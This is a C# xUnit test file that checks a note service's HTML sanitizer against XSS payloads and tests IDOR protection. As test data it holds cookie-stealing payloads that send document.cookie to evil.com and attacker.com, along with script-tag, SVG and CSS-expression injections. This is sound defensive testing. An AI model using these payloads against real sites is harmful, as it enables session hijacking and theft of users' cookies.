using Microsoft.EntityFrameworkCore;
using SafeVault.Web.Data;
using SafeVault.Web.Services;
using Xunit;

namespace SafeVault.Tests;

/// <summary>
/// Tests that verify XSS payloads are neutralized by HtmlSanitizer
/// before content is stored or rendered.
/// </summary>
public class XssTests
{
    private static AppDbContext CreateDb()
    {
        var options = new DbContextOptionsBuilder<AppDbContext>()
            .UseInMemoryDatabase(Guid.NewGuid().ToString())
            .Options;
        return new AppDbContext(options);
    }

    // ── Attack 1: Classic script tag injection ───────────────────────────────

    [Fact(DisplayName = "Script tag payload is stripped from note content")]
    public async Task ScriptTag_IsStripped()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var payload = "<script>alert('XSS attack!')</script><p>Harmless content</p>";

        var note = await svc.CreateNoteAsync(userId: 1, title: "Test", rawContent: payload);

        // ✅ <script> block removed; harmless <p> survives
        Assert.DoesNotContain("<script>", note.Content);
        Assert.DoesNotContain("alert(", note.Content);
        Assert.Contains("Harmless content", note.Content);
    }

    // ── Attack 2: onerror event attribute ───────────────────────────────────

    [Fact(DisplayName = "onerror event attribute is removed")]
    public async Task OnErrorAttribute_IsRemoved()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var payload = "<img src='x' onerror='fetch(\"https://evil.com/steal?c=\"+document.cookie)' />";

        var note = await svc.CreateNoteAsync(1, "Test", payload);

        Assert.DoesNotContain("onerror", note.Content);
        Assert.DoesNotContain("evil.com", note.Content);
    }

    // ── Attack 3: javascript: href ────────────────────────────────────────────

    [Fact(DisplayName = "javascript: href protocol is neutralized")]
    public async Task JavascriptHref_IsNeutralized()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var payload = "<a href='javascript:document.location=\"http://attacker.com?c=\"+document.cookie'>Click me</a>";

        var note = await svc.CreateNoteAsync(1, "Test", payload);

        Assert.DoesNotContain("javascript:", note.Content);
    }

    // ── Attack 4: SVG-based XSS ───────────────────────────────────────────────

    [Fact(DisplayName = "SVG-based XSS payload is sanitized")]
    public async Task SvgXss_IsSanitized()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var payload = "<svg onload='alert(1)'><animate attributeName='x' values='1' onbegin='alert(1)'/></svg>";

        var note = await svc.CreateNoteAsync(1, "Test", payload);

        Assert.DoesNotContain("onload", note.Content);
        Assert.DoesNotContain("onbegin", note.Content);
    }

    // ── Attack 5: Inline style-based CSS injection ────────────────────────────

    [Fact(DisplayName = "CSS expression injection via style is stripped")]
    public async Task CssExpressionInjection_IsStripped()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var payload = "<p style=\"width:expression(alert('XSS'))\">Hello</p>";

        var note = await svc.CreateNoteAsync(1, "Test", payload);

        Assert.DoesNotContain("expression(", note.Content);
    }

    // ── Attack 6: Stored XSS across update ───────────────────────────────────

    [Fact(DisplayName = "XSS payload injected via edit is also sanitized")]
    public async Task StoredXss_ViaEdit_IsSanitized()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        // Create clean note
        var note = await svc.CreateNoteAsync(1, "Clean", "<p>Clean content</p>");

        // Update with malicious payload
        await svc.UpdateNoteAsync(note.Id, 1, "Updated", "<p>Clean</p><script>stealData()</script>");

        var updated = await svc.GetNoteAsync(note.Id, 1);
        Assert.NotNull(updated);
        Assert.DoesNotContain("<script>", updated!.Content);
        Assert.Contains("Clean", updated.Content);
    }

    // ── Positive: Safe HTML is preserved ─────────────────────────────────────

    [Fact(DisplayName = "Safe HTML tags are preserved after sanitization")]
    public async Task SafeHtml_IsPreserved()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var safeContent = "<h2>Meeting Notes</h2><ul><li>Point A</li><li>Point B</li></ul><p><strong>Action:</strong> Follow up</p>";

        var note = await svc.CreateNoteAsync(1, "Notes", safeContent);

        Assert.Contains("<h2>", note.Content);
        Assert.Contains("<ul>", note.Content);
        Assert.Contains("<strong>", note.Content);
    }

    // ── IDOR: User cannot access another user's note ──────────────────────────

    [Fact(DisplayName = "User cannot read another user's note (IDOR protection)")]
    public async Task IDOR_UserCannotAccessOtherUsersNote()
    {
        var db = CreateDb();
        var svc = new NoteService(db);

        var note = await svc.CreateNoteAsync(userId: 1, title: "Private", rawContent: "Top secret");

        // User 2 tries to access user 1's note
        var result = await svc.GetNoteAsync(note.Id, userId: 2);

        Assert.Null(result);
    }
}
